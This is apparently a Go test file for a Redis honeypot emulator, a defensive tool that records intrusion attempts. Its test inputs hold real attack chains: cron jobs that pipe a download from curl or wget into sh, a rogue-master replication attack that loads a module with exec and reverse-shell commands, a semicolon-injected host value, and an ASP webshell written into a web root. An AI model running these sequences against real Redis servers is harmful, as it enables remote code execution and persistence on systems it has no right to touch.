package redis

import (
	"bufio"
	"bytes"
	"context"
	"crypto/sha1"
	"encoding/hex"
	"errors"
	"io"
	"io/fs"
	"maps"
	"net"
	"slices"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"
)

// testBackend records what the server asks of it. Replication runs on
// its own goroutine, so fields are read through mu.
type testBackend struct {
	dial     func(ctx context.Context, address string) (net.Conn, error) // nil: no route
	payloads map[string]string
	files    map[string][]byte
	sources  map[string]string
	dirs     map[string]bool
	users    map[string]bool
	block    chan struct{} // if set, Run waits for it to close
	notes    []string
	read     []string
	upstream []string
	runs     []string
	mu       sync.Mutex
}

func (b *testBackend) Note(cmd, reply string) {
	b.locked(func() { b.notes = append(b.notes, cmd+" => "+reply) })
}
func (b *testBackend) IsDir(p string) bool { return b.dirs[p] }
func (b *testBackend) UserExists(name string) bool {
	if b.users != nil {
		return b.users[name]
	}
	return name == "root" || name == "redis"
}

func (b *testBackend) locked(f func()) {
	b.mu.Lock()
	defer b.mu.Unlock()
	f()
}

func (b *testBackend) WriteFile(p string, data []byte, source string) error {
	b.locked(func() { b.files[p], b.sources[p] = data, source })
	return nil
}

func (b *testBackend) ReadFile(p string) ([]byte, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.read = append(b.read, p)
	if d, ok := b.files[p]; ok {
		return d, nil
	}
	return nil, fs.ErrNotExist
}

func (b *testBackend) Run(origin, cmd string) string {
	if b.block != nil {
		<-b.block
	}
	b.locked(func() { b.runs = append(b.runs, origin+": "+cmd) })
	if cmd == "id" {
		return "uid=0(root) gid=0(root) groups=0(root)\n"
	}
	return ""
}

func (b *testBackend) ReverseShell(origin, host, port string) {
	b.locked(func() { b.runs = append(b.runs, origin+": reverse shell to "+net.JoinHostPort(host, port)) })
}

func (b *testBackend) Dial(ctx context.Context, address string) (net.Conn, error) {
	if b.dial == nil {
		return nil, ErrNoRoute
	}
	return b.dial(ctx, address)
}

func (b *testBackend) Upstream(url, outcome string) {
	b.locked(func() { b.upstream = append(b.upstream, url+" "+outcome) })
}

// waitUpstream waits for n replication outcomes and returns them.
func (b *testBackend) waitUpstream(t *testing.T, n int) []string {
	t.Helper()
	for deadline := time.Now().Add(10 * time.Second); time.Now().Before(deadline); time.Sleep(10 * time.Millisecond) {
		b.mu.Lock()
		got := slices.Clone(b.upstream)
		b.mu.Unlock()
		if len(got) >= n {
			return got
		}
	}
	t.Fatalf("waited for %d replication outcomes; got %q", n, b.upstream)
	return nil
}

// waitRuns waits for n commands to have run, as cron jobs run in the
// background, and returns them.
func (b *testBackend) waitRuns(t *testing.T, n int) []string {
	t.Helper()
	var got []string
	for deadline := time.Now().Add(10 * time.Second); time.Now().Before(deadline); time.Sleep(5 * time.Millisecond) {
		b.locked(func() { got = slices.Clone(b.runs) })
		if len(got) >= n {
			return got
		}
	}
	t.Fatalf("waited for %d commands to run; got %q", n, got)
	return nil
}

func newTest(t *testing.T) (b *testBackend, send func(string) string) {
	t.Helper()
	return newTestWith(t, func(*Install) {})
}

// newTestWith serves an install that change adjusts.
func newTestWith(t *testing.T, change func(*Install)) (b *testBackend, send func(string) string) {
	t.Helper()
	in := &Install{
		CronSpool: "/var/spool/cron/",
		Started:   time.Now().Add(-49 * time.Hour), Hostname: "ml-node-01", Version: "6.0.16", User: "root", Group: "root",
		Bin: "/usr/local/bin/redis-server", Dir: "/var/lib/redis", Kernel: "Linux 6.8.0-49-generic x86_64", GCC: "13.2.0", PID: 1187,
		Keys: map[string]string{"backoffice_cache:config": "{}"},
	}
	change(in)
	inst := New(in)
	b = &testBackend{
		files: map[string][]byte{}, sources: map[string]string{}, payloads: map[string]string{},
		dirs: map[string]bool{"/var/lib/redis": true, "/var/spool/cron": true, "/root/.ssh": true, "/tmp": true},
	}
	client, server := net.Pipe()
	t.Cleanup(func() { client.Close() }) //nolint:errcheck // test cleanup
	go inst.ServeConn(t.Context(), server, b)
	r := bufio.NewReader(client)
	send = func(raw string) string {
		if _, err := client.Write([]byte(raw)); err != nil {
			return "closed"
		}
		_ = client.SetReadDeadline(time.Now().Add(2 * time.Second)) //nolint:errcheck // test
		rep, err := readReply(r)
		if err != nil {
			return "closed"
		}
		return rep
	}
	return b, send
}

// readReply reads one RESP2 reply, flattening arrays to their bulk strings.
func readReply(r *bufio.Reader) (string, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "", err
	}
	line = strings.TrimRight(line, "\r\n")
	switch line[0] {
	case '$':
		if line == "$-1" {
			return "(nil)", nil
		}
		var n int
		for _, c := range line[1:] {
			n = n*10 + int(c-'0')
		}
		buf := make([]byte, n+2)
		if _, err := r.Read(buf); err != nil {
			return "", err
		}
		return string(buf[:n]), nil
	case '*':
		var n int
		for _, c := range line[1:] {
			n = n*10 + int(c-'0')
		}
		var parts []string
		for range n {
			p, err := readReply(r)
			if err != nil {
				return "", err
			}
			parts = append(parts, p)
		}
		return strings.Join(parts, ","), nil
	}
	return line, nil
}

func resp(args ...string) string {
	var b strings.Builder
	b.WriteString("*" + strconv.Itoa(len(args)) + "\r\n")
	for _, a := range args {
		b.WriteString("$" + strconv.Itoa(len(a)) + "\r\n" + a + "\r\n")
	}
	return b.String()
}

func TestCronPlantRunsJob(t *testing.T) {
	b, send := newTest(t)
	job := "*/1 * * * * curl -fsSL http://198.51.100.8/r.sh | sh"
	for _, tt := range []struct{ raw, want string }{
		{"PING\r\n", "+PONG"},
		{resp("INFO", "server"), "# Server"},
		{resp("FLUSHALL"), "+OK"},
		{resp("SET", "backup1", "\n\n"+job+"\n\n"), "+OK"},
		{resp("CONFIG", "SET", "dir", "/var/spool/cron/"), "+OK"},
		{resp("CONFIG", "SET", "dbfilename", "root"), "+OK"},
		{resp("CONFIG", "SET", "dbfilename", "../x"), "-ERR Invalid argument"},
		{resp("CONFIG", "SET", "dir", "/nope"), "-ERR Changing directory: No such file or directory"},
		{resp("SAVE"), "+OK"},
		{resp("CONFIG", "GET", "dir"), "dir,/var/spool/cron"},
	} {
		if got := send(tt.raw); !strings.HasPrefix(got, tt.want) && !strings.Contains(got, tt.want) {
			t.Errorf("%q => %q, want %q", tt.raw, got, tt.want)
		}
	}
	saved := b.files["/var/spool/cron/root"]
	if !bytes.HasPrefix(saved, []byte("REDIS0009")) || !bytes.Contains(saved, []byte(job)) {
		t.Errorf("saved table = %q", saved)
	}
	if runs := b.waitRuns(t, 1); len(runs) != 1 || runs[0] != "redis cron job for root: curl -fsSL http://198.51.100.8/r.sh | sh" {
		t.Errorf("cron ran %q", runs)
	}
}

// TestSaveDoesNotWaitForCron checks that SAVE replies, and the server goes on
// serving, while a planted job is still running.
func TestSaveDoesNotWaitForCron(t *testing.T) {
	b, send := newTest(t)
	release := make(chan struct{})
	b.block = release
	for _, args := range [][]string{
		{"SET", "x", "\n* * * * * sleep 60\n"},
		{"CONFIG", "SET", "dir", "/var/spool/cron/"},
		{"CONFIG", "SET", "dbfilename", "root"},
		{"SAVE"},
		{"CONFIG", "SET", "dbfilename", "dump.rdb"},
	} {
		if got := send(resp(args...)); !strings.HasPrefix(got, "+OK") {
			t.Errorf("%q => %q, want +OK", args, got)
		}
	}
	b.locked(func() {
		if len(b.runs) != 0 {
			t.Errorf("job finished before it was released: %q", b.runs)
		}
	})
	close(release)
	if runs := b.waitRuns(t, 1); runs[0] != "redis cron job for root: sleep 60" {
		t.Errorf("cron ran %q", runs)
	}
}

// TestModuleLoadRejects checks that MODULE LOAD fails, as dlopen would, on
// files that are not shared objects for the server, and that EVAL runs
// nothing.
func TestModuleLoadRejects(t *testing.T) {
	b, send := newTest(t)
	b.files["/tmp/exp.so"] = []byte("\x7fELFmodule")
	b.files["/tmp/x86.so"] = fakeModule(1, "system.exec") // 32-bit on a 64-bit server
	for _, tt := range []struct{ raw, want string }{
		{resp("MODULE", "LOAD", "/tmp/exp.so"), "-ERR Error loading the extension"},
		{resp("MODULE", "LOAD", "/tmp/x86.so"), "-ERR Error loading the extension"},
		{resp("MODULE", "LOAD", "/tmp/missing.so"), "-ERR Error loading the extension"},
		{resp("MODULE", "LIST"), ""},
		{resp("EVAL", "return 1", "0"), "(nil)"},
		{resp("system.exec", "id"), "-ERR unknown command `system.exec`, with args beginning with: `id`, "},
	} {
		if got := send(tt.raw); !strings.HasPrefix(got, tt.want) {
			t.Errorf("%q => %q, want %q", tt.raw, got, tt.want)
		}
	}
	if !slices.Equal(b.read, []string{"/tmp/exp.so", "/tmp/x86.so", "/tmp/missing.so"}) {
		t.Errorf("read = %q, want each module", b.read)
	}
	if len(b.runs) != 0 {
		t.Errorf("ran %q", b.runs)
	}
}

// fakeModule returns a little-endian ELF shared object of class (1 for
// 32-bit, 2 for 64-bit) that names the Redis module entry point and cmds.
func fakeModule(class byte, cmds ...string) []byte {
	hdr := [64]byte{0x7f, 'E', 'L', 'F', class, 1, 1} // ELFDATA2LSB, EV_CURRENT
	hdr[16] = 3                                       // ET_DYN
	data := slices.Concat(hdr[:], []byte("\x00RedisModule_OnLoad\x00RedisModule_CreateCommand\x00module.c\x00libc.so.6\x00GLIBC_2.2.5\x00"))
	for _, c := range cmds {
		data = append(data, c+"\x00"...)
	}
	return data
}

// rogueMaster serves one replica connection as a master that answers the
// handshake and sends payload, recording the commands it receives.
func rogueMaster(t *testing.T, nc net.Conn, fullSync string, payload []byte, got chan<- []string) {
	t.Helper()
	defer nc.Close() //nolint:errcheck // test
	r := bufio.NewReader(nc)
	var cmds []string
	defer func() { got <- cmds }()
	for {
		args, err := readCommand(r)
		if err != nil {
			return
		}
		cmds = append(cmds, strings.Join(args, " "))
		switch strings.ToUpper(args[0]) {
		case "PING":
			_, err = nc.Write([]byte("+PONG\r\n"))
		case "PSYNC", "SYNC":
			_, _ = nc.Write(append([]byte(fullSync), payload...)) //nolint:errcheck // the replica reports a short payload
			return
		default:
			_, err = nc.Write([]byte("+OK\r\n"))
		}
		if err != nil {
			return
		}
	}
}

// TestReplicaFetchesAndRunsModule follows a rogue master the way Redis
// exploit kits drive one: the replica retries until the master listens,
// runs the handshake, writes the module where dbfilename points, and the
// loaded module's commands run in the persona's shell.
func TestReplicaFetchesAndRunsModule(t *testing.T) {
	b, send := newTest(t)
	mod := fakeModule(2, "system.exec", "system.rev")
	got := make(chan []string, 1)
	var attempts int
	b.dial = func(_ context.Context, address string) (net.Conn, error) {
		if address != "203.0.113.5:21000" {
			t.Errorf("dialed %q", address)
		}
		attempts++
		if attempts == 1 {
			return nil, syscall.ECONNREFUSED // the kit has not started listening yet
		}
		replica, master := net.Pipe()
		go rogueMaster(t, master, "+FULLRESYNC "+strings.Repeat("a", 40)+" 1\r\n\n$"+strconv.Itoa(len(mod))+"\r\n", mod, got)
		return replica, nil
	}
	for _, tt := range []struct{ raw, want string }{
		{resp("SLAVEOF", "203.0.113.5", "21000"), "+OK"},
		{resp("CONFIG", "SET", "dir", "/tmp"), "+OK"},
		{resp("CONFIG", "SET", "dbfilename", "exp.so"), "+OK"},
		{resp("SLAVEOF", "203.0.113.5", "21000"), "+OK Already connected to specified master"},
	} {
		if got := send(tt.raw); got != tt.want {
			t.Errorf("%q => %q, want %q", tt.raw, got, tt.want)
		}
	}
	if up := b.waitUpstream(t, 1); up[0] != "redis://203.0.113.5:21000 received "+strconv.Itoa(len(mod))+" bytes into /tmp/exp.so" {
		t.Errorf("upstream = %q", up)
	}
	if want := []string{"PING", "REPLCONF listening-port 6379", "REPLCONF capa eof capa psync2", "PSYNC ? -1"}; !slices.Equal(<-got, want) {
		t.Errorf("master saw a different handshake; want %q", want)
	}
	b.mu.Lock()
	if !bytes.Equal(b.files["/tmp/exp.so"], mod) || b.sources["/tmp/exp.so"] != "redis://203.0.113.5:21000" {
		t.Errorf("wrote %q from %q", b.files["/tmp/exp.so"], b.sources["/tmp/exp.so"])
	}
	b.mu.Unlock()
	for _, tt := range []struct{ raw, want string }{
		{resp("ROLE"), "slave,203.0.113.5,:21000,connected,:0"},
		{resp("INFO", "replication"), "master_link_status:up"},
		{resp("DBSIZE"), ":0"},
		{resp("MODULE", "LOAD", "./exp.so"), "+OK"},
		{resp("MODULE", "LOAD", "/tmp/exp.so"), "-ERR Error loading the extension"},
		{resp("MODULE", "LIST"), "name,system,ver,:1"},
		{resp("SLAVEOF", "NO", "ONE"), "+OK"},
		{resp("system.exec", "id"), "uid=0(root) gid=0(root) groups=0(root)\n"},
		{resp("SYSTEM.EXEC", "uname", "-a"), ""},
		{resp("system.rev", "203.0.113.5", "4444"), "+OK"},
		{resp("system.rev", "203.0.113.5;id", "4444"), "+OK"},
		{resp("MODULE", "UNLOAD", "system"), "+OK"},
		{resp("system.exec", "id"), "-ERR unknown command"},
	} {
		if got := send(tt.raw); !strings.Contains(got, tt.want) {
			t.Errorf("%q => %q, want %q", tt.raw, got, tt.want)
		}
	}
	want := []string{
		"redis module command system.exec: id",
		"redis module command system.exec: uname -a",
		"redis module command system.rev: reverse shell to 203.0.113.5:4444",
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if !slices.Equal(b.runs, want) {
		t.Errorf("ran %q, want %q", b.runs, want)
	}
}

// TestReplicaPayloadForms reads the payload forms masters send: a
// length, the EOF marker of a diskless sync, and SYNC on servers before
// PSYNC existed; a cron table that arrives this way runs.
func TestReplicaPayloadForms(t *testing.T) {
	mark := strings.Repeat("e", 40)
	job := "\n\n* * * * * wget -q -O- http://198.51.100.8/x | sh\n\n"
	for _, tt := range []struct {
		version, fullSync, trailer string
		handshake                  []string
	}{
		{"6.0.16", "+FULLRESYNC " + mark + " 0\r\n$EOF:" + mark + "\r\n", mark, []string{"PING", "REPLCONF listening-port 6379", "REPLCONF capa eof capa psync2", "PSYNC ? -1"}},
		{"2.6.17", "$" + strconv.Itoa(len(job)) + "\r\n", "", []string{"PING", "SYNC"}},
	} {
		t.Run(tt.version, func(t *testing.T) {
			b, send := newTestWith(t, func(in *Install) { in.Version = tt.version })
			got := make(chan []string, 1)
			b.dial = func(context.Context, string) (net.Conn, error) {
				replica, master := net.Pipe()
				go rogueMaster(t, master, tt.fullSync, []byte(job+tt.trailer), got)
				return replica, nil
			}
			send(resp("CONFIG", "SET", "dir", "/var/spool/cron"))
			send(resp("CONFIG", "SET", "dbfilename", "root"))
			send(resp("SLAVEOF", "198.51.100.7", "6379"))
			if up := b.waitUpstream(t, 1); !strings.HasSuffix(up[0], "bytes into /var/spool/cron/root") {
				t.Errorf("upstream = %q", up)
			}
			if h := <-got; !slices.Equal(h, tt.handshake) {
				t.Errorf("handshake = %q, want %q", h, tt.handshake)
			}
			b.mu.Lock()
			defer b.mu.Unlock()
			if string(b.files["/var/spool/cron/root"]) != job {
				t.Errorf("wrote %q", b.files["/var/spool/cron/root"])
			}
			if !slices.Equal(b.runs, []string{"redis cron job for root: wget -q -O- http://198.51.100.8/x | sh"}) {
				t.Errorf("ran %q", b.runs)
			}
		})
	}
}

func TestPasswordAndProtocol(t *testing.T) {
	_, send := newTest(t)
	for _, tt := range []struct{ raw, want string }{
		{resp("AUTH", "x"), "-ERR AUTH <password> called without any password configured"},
		{resp("CONFIG", "SET", "requirepass", "s3cret"), "+OK"},
		{resp("GET", "a"), "-NOAUTH Authentication required."},
		{resp("AUTH", "bad"), "-WRONGPASS"},
		{resp("AUTH", "s3cret"), "+OK"},
		{"set \"a b\" 'c d'\r\n", "+OK"},
		{resp("GET", "a b"), "c d"},
		{"POST / HTTP/1.1\r\n", "closed"},
	} {
		if got := send(tt.raw); !strings.HasPrefix(got, tt.want) {
			t.Errorf("%q => %q, want %q", tt.raw, got, tt.want)
		}
	}
}

func TestHTTPProtectionDropsBufferedReply(t *testing.T) {
	b, send := newTest(t)
	request := "GET / HTTP/1.1\r\nUser-Agent: scanner\r\nHost: 162.35.111.214:6379\r\nConnection: close\r\n\r\n"
	if got := send(request); got != "closed" {
		t.Fatalf("batched HTTP request => %q, want no response", got)
	}
	if len(b.notes) != 3 || !strings.Contains(b.notes[0], "(reply discarded before write) (error) ERR wrong number of arguments") ||
		!strings.Contains(b.notes[1], "(reply discarded before write)") ||
		!strings.Contains(b.notes[2], "possible security attack") {
		t.Errorf("notes = %q", b.notes)
	}
}

func TestHTTPProtectionPreservesAlreadyFlushedReply(t *testing.T) {
	b, send := newTest(t)
	if got := send("GET / HTTP/1.1\r\n"); !strings.HasPrefix(got, "-ERR wrong number of arguments") {
		t.Fatalf("fragmented request line => %q", got)
	}
	if got := send("Host: 162.35.111.214:6379\r\n"); got != "closed" {
		t.Fatalf("later Host header => %q, want closed", got)
	}
	if len(b.notes) != 2 || strings.Contains(b.notes[0], "discarded") {
		t.Errorf("notes for a flushed reply = %q", b.notes)
	}
}

func TestBinaryInlineInputRemainsPending(t *testing.T) {
	input := "PING\x00\nPING\r\n"
	args, err := readCommand(bufio.NewReader(strings.NewReader(input)))
	if args != nil || !errors.Is(err, errIncompleteBinaryInline) || !errors.Is(err, io.EOF) {
		t.Fatalf("NUL-bearing inline input = %q, %v", args, err)
	}

	input = "\x00" + strings.Repeat("x", maxInline)
	if _, err := readCommand(bufio.NewReader(strings.NewReader(input))); err != protocolError("too big inline request") {
		t.Fatalf("oversized pending input = %v", err)
	}

	_, send := newTestWith(t, func(in *Install) { in.Version = "5.0.14" })
	if got := send(resp("ECHO", "a\x00b\nc")); got != "a\x00b\nc" {
		t.Fatalf("binary RESP bulk argument = %q", got)
	}
}

func TestCRC64(t *testing.T) {
	if got := crc64([]byte("123456789")); got != 0xe9c6d914c4b8d9ca {
		t.Errorf("crc64 = %x, want e9c6d914c4b8d9ca", got)
	}
}

func TestProtocolErrorCloses(t *testing.T) {
	b, send := newTest(t)
	if got := send("*1\r\n$99999999\r\n"); got != "-ERR Protocol error: invalid bulk length" {
		t.Errorf("oversized bulk => %q", got)
	}
	if got := send("PING\r\n"); got != "closed" {
		t.Errorf("after protocol error => %q", got)
	}
	if len(b.notes) != 1 || b.notes[0] != "(protocol error) => (error) ERR Protocol error: invalid bulk length" {
		t.Errorf("notes = %q", b.notes)
	}
}

func TestReplyWriteFailureIsUnconfirmed(t *testing.T) {
	server, peer := net.Pipe()
	defer server.Close() //nolint:errcheck // test cleanup
	_ = peer.Close()
	b := &testBackend{}
	if writeReply(bufio.NewWriter(server), b, "PING", simple("PONG")) {
		t.Fatal("write succeeded after peer disconnect")
	}
	if len(b.notes) != 1 || b.notes[0] != "PING => (reply delivery unconfirmed) PONG" {
		t.Errorf("notes = %q", b.notes)
	}
}

func TestVersionedReplies(t *testing.T) {
	for _, tt := range []struct {
		version   string
		raw, want string
	}{
		{"2.8.17", resp("AUTH", "x"), "-ERR Client sent AUTH, but no password is set"},
		{"2.8.17", resp("HELLO"), "-ERR unknown command 'HELLO'"},
		{"2.8.17", resp("REPLICAOF", "a", "1"), "-ERR unknown command 'REPLICAOF'"},
		{"5.0.3", resp("x", "y"), "-ERR unknown command `x`, with args beginning with: `y`, "},
		{"6.2.14", resp("CONFIG", "SET", "requirepass", "p"), "+OK"},
		{"7.2.4", resp("CONFIG", "SET", "dir", "/tmp"), "-ERR CONFIG SET failed (possibly related to argument 'dir') - can't set protected config"},
		{"7.2.4", resp("x", "y"), "-ERR unknown command 'x', with args beginning with: 'y' "},
		{"7.2.4", resp("MODULE", "LOAD", "/tmp/x.so"), "-ERR MODULE command not allowed."},
	} {
		_, send := newTestWith(t, func(in *Install) { in.Version = tt.version })
		if got := send(tt.raw); !strings.HasPrefix(got, tt.want) {
			t.Errorf("%s: %q => %q, want %q", tt.version, tt.raw, got, tt.want)
		}
	}
	_, send := newTestWith(t, func(in *Install) { in.Version = "6.2.14" })
	send(resp("CONFIG", "SET", "requirepass", "p"))
	if got := send(resp("AUTH", "q")); got != "-WRONGPASS invalid username-password pair or user is disabled." {
		t.Errorf("6.2 wrong password => %q", got)
	}
}

func TestVersionedInfoFields(t *testing.T) {
	for _, version := range []string{"5.0.14", "6.0.16"} {
		_, send := newTestWith(t, func(in *Install) { in.Version = version })
		got := send(resp("INFO"))
		for _, field := range []string{"io_threads_active", "tracking_clients", "clients_in_timeout_table"} {
			if strings.Contains(got, "\r\n"+field+":") != (version == "6.0.16") {
				t.Errorf("Redis %s INFO has unexpected presence of %s", version, field)
			}
		}
	}
}

func TestInfoClusterAndReplicationBacklog(t *testing.T) {
	for _, tt := range []struct {
		version string
		cluster bool
		replIDs bool
	}{
		{"2.8.17", false, false},
		{"3.0.7", true, false},
		{"5.0.14", true, true},
	} {
		t.Run(tt.version, func(t *testing.T) {
			_, send := newTestWith(t, func(in *Install) { in.Version = tt.version })
			const cluster = "# Cluster\r\ncluster_enabled:0\r\n"
			all := send(resp("INFO"))
			if strings.Contains(all, cluster) != tt.cluster {
				t.Errorf("default INFO cluster section present = %t, want %t", strings.Contains(all, cluster), tt.cluster)
			}
			wantCluster := ""
			if tt.cluster {
				wantCluster = cluster
			}
			if got := send(resp("INFO", "cluster")); got != wantCluster {
				t.Errorf("INFO cluster = %q, want %q", got, wantCluster)
			}
			repl := send(resp("INFO", "replication"))
			for _, field := range []string{
				"master_repl_offset:0", "repl_backlog_active:0", "repl_backlog_size:1048576",
				"repl_backlog_first_byte_offset:0", "repl_backlog_histlen:0",
			} {
				if !strings.Contains(repl, "\r\n"+field+"\r\n") {
					t.Errorf("replication INFO is missing %s", field)
				}
			}
			for _, field := range []string{"master_replid:", "master_replid2:", "second_repl_offset:-1\r\n"} {
				if strings.Contains(repl, "\r\n"+field) != tt.replIDs {
					t.Errorf("replication INFO has unexpected presence of %q", field)
				}
			}
		})
	}
}

func TestInfoBuildIDIsStableAcrossRestarts(t *testing.T) {
	t1 := time.Now().Add(-time.Hour)
	run := func(version string, started time.Time, pid int) (build, runtime string) {
		_, send := newTestWith(t, func(in *Install) {
			in.Version, in.Started, in.PID = version, started, pid
		})
		for line := range strings.SplitSeq(send(resp("INFO", "server")), "\r\n") {
			name, value, _ := strings.Cut(line, ":")
			switch name {
			case "redis_build_id":
				build = value
			case "run_id":
				runtime = value
			}
		}
		return build, runtime
	}
	build1, run1 := run("5.0.14", t1, 958)
	build2, run2 := run("5.0.14", t1.Add(30*time.Minute), 961)
	build3, _ := run("6.0.16", t1.Add(30*time.Minute), 961)
	if len(build1) != 16 || build1 != build2 || build1 == build3 {
		t.Errorf("build IDs for initial, restarted, upgraded server = %q, %q, %q", build1, build2, build3)
	}
	if run1 == "" || run2 == "" || run1 == run2 || strings.HasPrefix(run1, build1) || strings.HasPrefix(run2, build2) {
		t.Errorf("run IDs = %q and %q, want independent values for the two processes", run1, run2)
	}
}

func TestRDBFormats(t *testing.T) {
	keys := map[string]string{"k": "v"}
	for version, want := range map[string]string{"2.8.17": "REDIS0006", "3.2.12": "REDIS0007", "6.0.16": "REDIS0009", "7.2.4": "REDIS0011"} {
		data := New(&Install{Version: version}).rdb(keys, time.Unix(0, 0))
		if !bytes.HasPrefix(data, []byte(want)) || !bytes.Contains(data, []byte("\x00\x01k\x01v")) {
			t.Errorf("%s: rdb = %q, want %s", version, data, want)
		}
		if old := !bytes.Contains(data, []byte("redis-ver")); old != (version == "2.8.17") {
			t.Errorf("%s: aux fields present = %t", version, !old)
		}
	}
}

func TestWindowsPaths(t *testing.T) {
	b, send := newTestWith(t, func(in *Install) {
		in.Platform, in.Version, in.Dir, in.User = Windows, "3.0.504", `C:\Program Files\Redis`, "NETWORK SERVICE"
	})
	b.dirs[`C:\inetpub\wwwroot`] = true
	for _, tt := range []struct{ raw, want string }{
		{resp("SET", "x", "<%eval request(\"c\")%>"), "+OK"},
		{resp("CONFIG", "SET", "dir", `C:/inetpub/wwwroot/`), "+OK"},
		{resp("CONFIG", "SET", "dbfilename", "x.asp"), "+OK"},
		{resp("SAVE"), "+OK"},
	} {
		if got := send(tt.raw); got != tt.want {
			t.Errorf("%q => %q, want %q", tt.raw, got, tt.want)
		}
	}
	if !bytes.Contains(b.files[`C:\inetpub\wwwroot\x.asp`], []byte(`<%eval request("c")%>`)) {
		t.Errorf("files = %q", b.files)
	}
}

func (b *testBackend) Payload(name string, data []byte) {
	b.locked(func() { b.payloads[name] = string(data) })
}

// TestPayloadsCaptured checks that values and scripts reach the backend
// once each, that reads hand over nothing, and that a master with no route
// is given up on at once.
func TestPayloadsCaptured(t *testing.T) {
	b, send := newTest(t)
	cron := "\n\n*/1 * * * * curl -fsSL http://198.51.100.8/r.sh | sh\n\n"
	key := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH attacker@host"
	script := "return redis.call('get', KEYS[1])"
	for _, raw := range []string{
		resp("SET", "backup1", cron),
		resp("SET", "backup1", cron),
		resp("MSET", "a/b", key, "c", "1"),
		resp("EVAL", script, "1", "x"),
		resp("SLAVEOF", "198.51.100.9", "8886"),
		resp("SLAVEOF", "NO", "ONE"),
		resp("GET", "backup1"),
	} {
		send(raw)
	}
	sum := sha1.Sum([]byte(script))
	want := map[string]string{
		"redis-key-backup1": cron,
		"redis-key-a_b":     key,
		"redis-key-c":       "1",
		"redis-script-" + hex.EncodeToString(sum[:]) + ".lua": script,
	}
	if !maps.Equal(b.payloads, want) {
		t.Errorf("payloads = %q, want %q", b.payloads, want)
	}
	if got := b.waitUpstream(t, 1); len(got) != 1 || !strings.HasPrefix(got[0], "redis://198.51.100.9:8886 sync failed after 1 attempt(s): unreachable: no route to master") {
		t.Errorf("upstream = %q", got)
	}
}

func TestRedis5InfoSections(t *testing.T) {
	_, send := newTestWith(t, func(in *Install) {
		in.Version = "5.0.14"
	})
	readInfo := func(raw string) map[string]string {
		result := make(map[string]string)
		for line := range strings.SplitSeq(raw, "\r\n") {
			if key, val, ok := strings.Cut(line, ":"); ok {
				result[key] = val
			}
		}
		return result
	}
	info := readInfo(send(resp("INFO")))
	for field, want := range map[string]string{
		"cluster_enabled": "0", "repl_backlog_size": "1048576", "second_repl_offset": "-1",
		"used_memory_scripts": "0", "number_of_cached_scripts": "0", "aof_last_write_status": "ok",
		"rdb_current_bgsave_time_sec": "-1", "aof_rewrite_scheduled": "0", "sync_full": "0",
	} {
		if info[field] != want {
			t.Errorf("INFO %s = %q, want %q", field, info[field], want)
		}
	}
	replID := info["master_replid"]
	if len(replID) != 40 || replID == info["run_id"] || strings.HasPrefix(replID, info["redis_build_id"]) {
		t.Error("expected a replication ID independent of the run and build IDs")
	}
	if got := readInfo(send(resp("INFO", "replication")))["master_replid"]; got != replID {
		t.Error("replication ID changed between INFO calls")
	}
	memory := readInfo(send(resp("INFO", "memory")))
	for _, field := range []string{
		"used_memory_peak_perc", "used_memory_overhead", "used_memory_startup", "used_memory_dataset",
		"allocator_allocated", "allocator_active", "allocator_resident", "mem_fragmentation_bytes",
	} {
		if memory[field] == "" || memory[field] != info[field] {
			t.Errorf("INFO memory %s = %q, default INFO = %q", field, memory[field], info[field])
		}
	}
	if _, ok := memory["rdb_last_save_time"]; ok {
		t.Error("INFO memory contained a persistence field")
	}
}

func TestRedis62HaikuInfo(t *testing.T) {
	inst := New(&Install{
		Started:           time.Now().Add(-6 * 24 * time.Hour),
		Hostname:          "shredder",
		Version:           "6.2.14",
		Platform:          Haiku,
		User:              "user",
		Group:             "root",
		Bin:               "/boot/system/bin/redis-server",
		Conf:              "/boot/system/settings/redis.conf",
		Dir:               "/boot/home/config/var/redis",
		Kernel:            "Haiku 1 x86_64",
		GCC:               "13.3.0",
		TotalSystemMemory: 8192 << 20,
		PID:               335,
		PPID:              1,
		Keys:              map[string]string{"k": "v"},
	})
	raw := inst.info(inst.client("198.51.100.1"), "", time.Now())
	if !strings.Contains(raw, "# Modules\r\n") {
		t.Errorf("Redis 6.2 INFO missing # Modules section:\n%s", raw)
	}
	kv := map[string]string{}
	for line := range strings.SplitSeq(raw, "\r\n") {
		if k, v, ok := strings.Cut(line, ":"); ok {
			kv[k] = v
		}
	}
	// The order of redis 6.2.14's genRedisInfoString.
	var order []string
	server, _, _ := strings.Cut(strings.TrimPrefix(raw, "# Server\r\n"), "\r\n\r\n")
	for line := range strings.SplitSeq(server, "\r\n") {
		k, _, _ := strings.Cut(line, ":")
		order = append(order, k)
	}
	if want := strings.Fields(`redis_version redis_git_sha1 redis_git_dirty redis_build_id redis_mode os arch_bits
		monotonic_clock multiplexing_api atomicvar_api gcc_version process_id process_supervised run_id tcp_port
		server_time_usec uptime_in_seconds uptime_in_days hz configured_hz lru_clock executable config_file
		io_threads_active`); !slices.Equal(order, want) {
		t.Errorf("Redis 6.2 INFO server fields = %q, want %q", order, want)
	}
	for field, want := range map[string]string{
		"atomicvar_api":             "c11-builtin",
		"monotonic_clock":           "POSIX clock_gettime",
		"mem_allocator":             "libc",
		"total_system_memory":       "8589934592",
		"total_system_memory_human": "8.00G",
		"process_supervised":        "no",
		"cluster_connections":       "0",
		"maxclients":                "10000",
		"lazyfreed_objects":         "0",
		"module_fork_in_progress":   "0",
		"unexpected_error_replies":  "0",
	} {
		if kv[field] != want {
			t.Errorf("Redis 6.2 Haiku INFO %s = %q, want %q", field, kv[field], want)
		}
	}
	for _, field := range []string{
		"used_memory_peak_human", "used_memory_overhead", "allocator_allocated",
		"rdb_last_bgsave_time_sec", "total_net_input_bytes", "total_reads_processed",
	} {
		if kv[field] == "" {
			t.Errorf("Redis 6.2 Haiku INFO missing %s", field)
		}
	}
}

func TestSystemCrontabSkipsUnknownUsers(t *testing.T) {
	b, send := newTest(t)
	b.dirs["/etc/cron.d"] = true
	b.users = map[string]bool{"root": true}

	send(resp("SET", "k1", "\n\n*/2 * * * * root echo ok\n\n"))
	send(resp("SET", "k2", "\n\n@hourly python -c \"print(1)\"\n\n"))
	send(resp("CONFIG", "SET", "dir", "/etc/cron.d"))
	send(resp("CONFIG", "SET", "dbfilename", "zzh"))
	if got := send(resp("SAVE")); got != "+OK" {
		t.Fatalf("SAVE = %q", got)
	}

